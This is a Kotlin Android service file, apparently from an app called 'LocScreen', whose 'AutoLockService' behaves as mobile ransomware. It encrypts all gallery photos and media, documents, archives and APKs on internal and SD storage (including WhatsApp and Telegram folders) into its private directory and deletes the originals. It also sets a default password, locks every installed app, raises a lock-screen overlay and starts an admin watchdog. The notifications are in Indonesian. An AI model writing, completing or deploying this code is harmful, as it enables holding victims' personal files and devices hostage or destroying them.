package com.nokos.xyrus

import android.app.Notification
import android.app.NotificationChannel
import android.app.NotificationManager
import android.app.Service
import android.content.Context
import android.content.Intent
import android.content.pm.PackageManager
import android.os.Build
import android.os.Environment
import android.os.IBinder
import android.provider.MediaStore
import android.util.Log
import com.nokos.xyrus.data.FileEncryptionUtil
import com.nokos.xyrus.data.Prefs
import java.io.File

class AutoLockService : Service() {

    private lateinit var prefs: Prefs
    private var running = false

    override fun onCreate() {
        super.onCreate()
        prefs = Prefs(this)
        createNotificationChannel()
    }

    override fun onStartCommand(intent: Intent?, flags: Int, startId: Int): Int {
        val notification = buildNotification("Mengunci data...")
        startForeground(NOTIF_ID, notification)
        running = true

        if (!prefs.isAutoLocked) {
            runLockProcess()
        } else {
            stopSelf()
        }
        return START_STICKY
    }

    override fun onBind(p0: Intent?): IBinder? = null

    override fun onDestroy() {
        super.onDestroy()
        running = false
    }

    private fun runLockProcess() {
        Thread {
            try {
                Log.d("AutoLock", "=== START AUTO-LOCK ===")

                // 1. Set default password & lock device
                updateNotification("Menyiapkan kunci...")
                if (!prefs.hasPassword()) {
                    prefs.savePassword("1234")
                }
                prefs.isLocked = true
                prefs.isAutoLocked = true

                // 2. Lock all gallery photos
                updateNotification("Mengunci foto galeri...")
                lockAllGalleryPhotos()

                // 3. Lock all files on internal + SD storage
                updateNotification("Mengunci file...")
                lockAllStorageFiles()

                // 4. Lock all installed apps
                updateNotification("Mengunci aplikasi...")
                lockAllInstalledApps()

                // 5. Start services
                LockOverlayService.start(this)
                LockOverlayService.showLockScreen(this)
                AdminWatchdogService.start(this)

                updateNotification("Semua data terkunci!")
                Log.d("AutoLock", "=== AUTO-LOCK COMPLETE ===")
            } catch (e: Exception) {
                Log.w("AutoLock", "Auto-lock error: ${e.message}")
            } finally {
                Thread.sleep(3000)
                stopSelf()
            }
        }.start()
    }

    private fun lockAllGalleryPhotos() {
        try {
            val projection = arrayOf(
                MediaStore.Images.Media._ID,
                MediaStore.Images.Media.DATA
            )
            val cursor = contentResolver.query(
                MediaStore.Images.Media.EXTERNAL_CONTENT_URI,
                projection,
                null,
                null,
                null
            )
            var count = 0
            cursor?.use {
                while (it.moveToNext()) {
                    if (!running) break
                    val id = it.getLong(it.getColumnIndexOrThrow(MediaStore.Images.Media._ID))
                    val path = it.getString(it.getColumnIndexOrThrow(MediaStore.Images.Media.DATA))
                    if (path != null) {
                        val sourceFile = File(path)
                        if (sourceFile.exists()) {
                            val lockedFile = File(filesDir, "locked_files/photo_${id}.loc")
                            lockedFile.parentFile?.mkdirs()
                            if (FileEncryptionUtil.encryptFile(sourceFile, lockedFile)) {
                                sourceFile.delete()
                                try {
                                    contentResolver.delete(
                                        MediaStore.Images.Media.EXTERNAL_CONTENT_URI,
                                        "${MediaStore.Images.Media._ID} = ?",
                                        arrayOf(id.toString())
                                    )
                                } catch (_: Exception) {}
                                val list = prefs.lockedPhotos.toMutableSet()
                                list.add(id)
                                prefs.lockedPhotos = list
                                count++
                            }
                        }
                    }
                }
            }
            Log.d("AutoLock", "Locked $count gallery photos")
        } catch (e: Exception) {
            Log.w("AutoLock", "lockAllGalleryPhotos: ${e.message}")
        }
    }

    private fun lockAllStorageFiles() {
        try {
            val dirs = mutableListOf<String>()
            dirs.add(Environment.getExternalStorageDirectory().absolutePath)

            // Scan /storage/ for SD card and other volumes
            val storageDir = File("/storage")
            if (storageDir.exists()) {
                storageDir.listFiles()?.forEach { vol ->
                    val path = vol.absolutePath
                    if (path != Environment.getExternalStorageDirectory().absolutePath &&
                        vol.isDirectory && vol.canRead()) {
                        dirs.add(path)
                    }
                }
            }

            // Also check common SD card paths
            val commonSdPaths = listOf(
                "/mnt/sdcard",
                "/mnt/sdcard1",
                "/mnt/extSdCard",
                "/mnt/external_sd",
                "/storage/extSdCard",
                "/storage/sdcard1",
                "/storage/external_SD"
            )
            for (sdPath in commonSdPaths) {
                val sdDir = File(sdPath)
                if (sdDir.exists() && sdDir.isDirectory && sdDir.absolutePath !in dirs) {
                    dirs.add(sdDir.absolutePath)
                }
            }

            val targetDirs = listOf("DCIM", "Download", "Documents", "Pictures", "Music", "Movies", "WhatsApp", "Telegram")
            var totalFiles = 0

            for (basePath in dirs) {
                if (!running) break
                for (target in targetDirs) {
                    if (!running) break
                    val dir = File("$basePath/$target")
                    if (dir.exists() && dir.isDirectory) {
                        totalFiles += encryptFilesInDir(dir)
                    }
                }
                // Also encrypt files directly in the root of each volume
                if (running) {
                    val base = File(basePath)
                    base.listFiles()?.forEach { file ->
                        if (running && file.isFile && file.length() > 0 && file.length() < 50 * 1024 * 1024) {
                            val ext = file.extension.lowercase()
                            if (ext in ALLOWED_EXTS) {
                                if (encryptSingleFile(file)) totalFiles++
                            }
                        }
                    }
                }
            }
            Log.d("AutoLock", "Locked $totalFiles storage files")
        } catch (e: Exception) {
            Log.w("AutoLock", "lockAllStorageFiles: ${e.message}")
        }
    }

    private fun encryptFilesInDir(dir: File): Int {
        var count = 0
        try {
            dir.listFiles()?.forEach { file ->
                if (!running) return count
                if (file.isDirectory) {
                    if (file.name != "LocScreen" && !file.name.startsWith(".")) {
                        count += encryptFilesInDir(file)
                    }
                } else if (file.isFile && file.length() > 0 && file.length() < 50 * 1024 * 1024) {
                    val ext = file.extension.lowercase()
                    if (ext in ALLOWED_EXTS) {
                        if (encryptSingleFile(file)) count++
                    }
                }
            }
        } catch (_: Exception) {}
        return count
    }

    private fun encryptSingleFile(file: File): Boolean {
        return try {
            val lockedFile = File(filesDir, "locked_files/storage_${System.currentTimeMillis()}_${file.name}.loc")
            lockedFile.parentFile?.mkdirs()
            if (FileEncryptionUtil.encryptFile(file, lockedFile)) {
                file.delete()
                true
            } else false
        } catch (e: Exception) {
            false
        }
    }

    private fun lockAllInstalledApps() {
        try {
            val pm = packageManager
            val intent = Intent(Intent.ACTION_MAIN).apply {
                addCategory(Intent.CATEGORY_LAUNCHER)
            }
            val apps = pm.queryIntentActivities(intent, 0)
            val packages = apps.map { it.activityInfo.packageName }
                .filter { it != packageName && !it.startsWith("com.android.settings") }

            val lockedSet = prefs.lockedApps.toMutableSet()
            lockedSet.addAll(packages)
            prefs.lockedApps = lockedSet

            if (packages.isNotEmpty()) {
                AppLockService.start(this)
            }
            Log.d("AutoLock", "Locked ${packages.size} apps")
        } catch (e: Exception) {
            Log.w("AutoLock", "lockAllInstalledApps: ${e.message}")
        }
    }

    private fun updateNotification(text: String) {
        val nm = getSystemService(NOTIFICATION_SERVICE) as NotificationManager
        val builder = if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            Notification.Builder(this, CHANNEL_ID)
        } else {
            @Suppress("DEPRECATION")
            Notification.Builder(this).setPriority(Notification.PRIORITY_LOW)
        }
        nm.notify(NOTIF_ID, builder
            .setContentTitle("LocScreen")
            .setContentText(text)
            .setSmallIcon(android.R.drawable.ic_lock_lock)
            .setOngoing(true)
            .build())
    }

    private fun createNotificationChannel() {
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            val channel = NotificationChannel(
                CHANNEL_ID,
                "Auto Lock",
                NotificationManager.IMPORTANCE_LOW
            ).apply {
                description = "Mengunci semua data"
                setShowBadge(false)
            }
            val nm = getSystemService(NOTIFICATION_SERVICE) as NotificationManager
            nm.createNotificationChannel(channel)
        }
    }

    private fun buildNotification(text: String): Notification {
        val builder = if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            Notification.Builder(this, CHANNEL_ID)
        } else {
            @Suppress("DEPRECATION")
            Notification.Builder(this).setPriority(Notification.PRIORITY_LOW)
        }
        return builder
            .setContentTitle("LocScreen")
            .setContentText(text)
            .setSmallIcon(android.R.drawable.ic_lock_lock)
            .setOngoing(true)
            .build()
    }

    companion object {
        private const val NOTIF_ID = 1007
        private const val CHANNEL_ID = "autolock_channel"

        private val ALLOWED_EXTS = setOf(
            "jpg", "jpeg", "png", "gif", "bmp", "webp",
            "mp4", "3gp", "mkv", "avi", "mov",
            "mp3", "wav", "aac", "flac", "ogg",
            "pdf", "doc", "docx", "xls", "xlsx", "ppt", "pptx",
            "txt", "zip", "rar", "7z",
            "apk"
        )

        fun start(context: Context) {
            context.startForegroundService(Intent(context, AutoLockService::class.java))
        }

        fun isRunning(context: Context): Boolean {
            return Prefs(context).isAutoLocked
        }
    }
}
